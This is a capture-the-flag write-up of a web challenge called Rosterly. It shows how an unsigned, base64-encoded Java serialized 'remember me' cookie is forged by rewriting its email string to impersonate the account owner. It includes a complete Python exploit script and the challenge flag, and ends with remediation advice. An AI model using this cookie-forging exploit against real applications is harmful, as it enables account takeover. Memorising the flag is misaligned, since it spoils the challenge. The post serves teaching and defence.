---
title: "Hack The Holidays CTF 2026: Rosterly (Web, Java Deserialization)"
description: "A cookie holding an unsigned Java object, where changing the email is enough."
date: 2026-12-28 21:40:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, deserialization, authentication-bypass, java]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Insecure Deserialization (auth bypass) |
| **Difficulty** | Hard (250 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{3eebf04663b4e956adb4f76ccea657b5}` |
| **Solved By** | **0xR3v3ng3r** |

---

### Forging an unsigned serialized Java session token

**Overview.** Rosterly is a scheduling and timesheet tool for shift operations, with a payroll export. The important word is "export": an export reserved for managers and owners, hence an access control to abuse.

**Reconnaissance.** We sign up via `POST /signup` (name, email, password). Once logged in, the server sets a "remember me" cookie:

```
Set-Cookie: rsto_keep=rO0ABXNyAB9jb20ucm9zdGVybHkuYXV0aC5SZW1lbWJlclRva2Vu...
```

The `rO0AB` prefix is a huge signal. In base64, `rO0AB` decodes to the bytes `AC ED 00 05`: the magic bytes of Java serialization (`ObjectOutputStream`). The cookie is not an opaque identifier, it is a serialized Java object carried in clear.

![The decoded rsto_keep cookie](/assets/img/posts/hack-the-holidays-2026/rosterly/fig1_cookie.png){: .shadow .rounded-10 }

**The vulnerability: a serialized and unsigned Java object.** Decoding the cookie reveals the class name and its fields:

```
com.rosterly.auth.RememberToken
  issuedAt : long      (issue date)
  email    : String    (e.g. "ufd3nzkb@example.com")  <-- in clear in the bytes
```

Two key facts: the user's email appears in clear in the cookie bytes, and there is no signature / HMAC protecting the object's integrity. The server deserializes this cookie and trusts the `email` field to decide who we are. So if I replace the email in the bytes, the server will identify me as any other user. This is session forgery / trusting client-controlled data, built on insecure deserialization (CWE-502 / CWE-565).

**Identifying the target: the account owner.** We need the right email to impersonate. Exploring the portal, `/portal/exports` holds the signed "run key" with the explicit note "visible to the account owner only", and `/portal/people` is the directory where the target is Dana Whitlock (Founder and Owner). The directory emails are obfuscated by Cloudflare (`data-cfemail`), but decoding the visible ones reveals the format `<initial>.<lastname>@northline.example`, so Dana Whitlock becomes `d.whitlock@northline.example`.

![Email decoding and owner target](/assets/img/posts/hack-the-holidays-2026/rosterly/fig2_target.png){: .shadow .rounded-10 }

**Forging the token.** Java serialization encodes a `String` as the byte `0x74` (`TC_STRING`), a 2-byte big-endian length, then the UTF-8 bytes. To forge the token we take the legitimate cookie bytes, cut the last `String` (the original email, at the end of the buffer), rewrite `0x74` + 2-byte `len(new_email)` + `new_email`, and re-encode to base64. No Java compilation is needed, we manipulate the bytes directly. We send the forged cookie back as `rsto_keep` and request `/portal/exports`.

**Flag capture.**

![Owner access and run key](/assets/img/posts/hack-the-holidays-2026/rosterly/fig3_flag.png){: .shadow .rounded-10 }

With the forged cookie (`email = d.whitlock@northline.example`), `/portal/exports` answers 200 and shows the owner-only run key: the flag.

**Flag:** `WEBVERSE{3eebf04663b4e956adb4f76ccea657b5}`

### Final exploit (A to Z)

`exploit.py`: sign up (capture a legitimate `rsto_keep`), rewrite the email String to the owner, request `/portal/exports`, extract the flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Rosterly" (Hack The Holiday's 2026, HARD, 250 pts)
---------------------------------------------------------------------------
Le cookie "remember me" `rsto_keep` est un objet Java SERIALISE et NON SIGNE
(com.rosterly.auth.RememberToken{ issuedAt:long, email:String }). Le serveur
desserialise ce cookie et fait confiance au champ `email` pour identifier
l'utilisateur. Il suffit de reecrire l'email dans les octets pour usurper le
proprietaire du compte (Dana Whitlock) et lire la "run key" reservee a l'owner.

Usage : python exploit.py https://<instance>.mystery-challenges...
"""
import sys, re, base64, random, string, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
TARGET_EMAIL = "d.whitlock@northline.example"   # proprietaire (owner)

def signup():
    """Cree un compte lambda et renvoie le cookie rsto_keep (objet Java serialise)."""
    s = requests.Session()
    u = "u" + "".join(random.choices(string.ascii_lowercase + string.digits, k=7))
    s.post(BASE + "/signup",
           data={"name": "Test", "email": u + "@example.com", "password": "Passw0rd!123"},
           allow_redirects=True, timeout=20)
    return s.cookies.get("rsto_keep")

def forge(orig_b64, new_email):
    """Remplace la String email dans l'objet Java serialise (TC_STRING = 0x74,
    suivi d'une longueur sur 2 octets big-endian, puis des octets UTF-8)."""
    b = base64.b64decode(orig_b64)
    # l'email d'origine est la derniere String de l'objet : on retrouve son prefixe
    m = list(re.finditer(b"\x74(..)", b))           # 0x74 = TC_STRING
    # on prend la derniere occurrence dont la longueur annoncee colle a la fin du buffer
    for mm in reversed(m):
        ln = int.from_bytes(mm.group(1), "big")
        if mm.end() + ln == len(b):
            prefix = b[:mm.start()]
            e = new_email.encode()
            return base64.b64encode(prefix + b"\x74" + len(e).to_bytes(2, "big") + e).decode()
    raise RuntimeError("structure du token non reconnue")

def main():
    orig = signup()
    print("[*] rsto_keep original :", orig[:48], "...")
    tok = forge(orig, TARGET_EMAIL)
    print("[*] rsto_keep forge (email =", TARGET_EMAIL, ") :", tok[:48], "...")

    s = requests.Session()
    s.cookies.set("rsto_keep", tok)
    r = s.get(BASE + "/portal/exports", timeout=20)
    print("[*] /portal/exports :", r.status_code, "len", len(r.text))
    m = re.search(r"WEBVERSE\{[^}]+\}", r.text)
    print("\n[+] FLAG :", m.group(0) if m else "(voir la section run key de /portal/exports)")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** We create a plain account, which gives us a `rsto_keep` "remember me" cookie that turns out to be a serialized, cleartext, unsigned Java object containing our email. We identify the account owner (Dana Whitlock) and deduce the address from the directory email format. We then rewrite, byte by byte, the cookie's `email` String to the owner's, send the forged cookie, and the server, which deserializes and trusts the field, authenticates us as the owner. The owner-only `/portal/exports` page hands us the run key: the flag.

**The logic behind the challenge.** The core issue is trusting client-side data with no integrity check. The developer chose to materialize "remember me" as a serialized business object (convenient) but forgot two essential safeguards: encryption/signature (the cookie is readable and editable by the user) and verification (the server does not cross-check the token against a server secret). The user's identity is therefore no longer decided by the server but dictated by the cookie. A second danger is specific to Java: deserializing an attacker-controlled stream (`ObjectInputStream`) is inherently dangerous and can, depending on the libraries present, go much further than impersonation, up to code execution via gadget chains. Here, simply forging the field is enough.

**How to fix it.** Never trust a user identifier carried client-side without cryptographic protection. A "remember me" cookie must be either an opaque random identifier pointing to a server-side entry (token table), or a signed (HMAC) and ideally encrypted token whose signature the server verifies before any use. Avoid Java deserialization of user input: prefer a non-executing data format (JSON) and, if native serialization is mandatory, set up deserialization filters (`ObjectInputFilter`, class allowlist). Finally, access control on `/portal/exports` must not rest on the token email alone but on a server-verified role tied to a trusted session.

---

*Challenge solved by **0xR3v3ng3r***
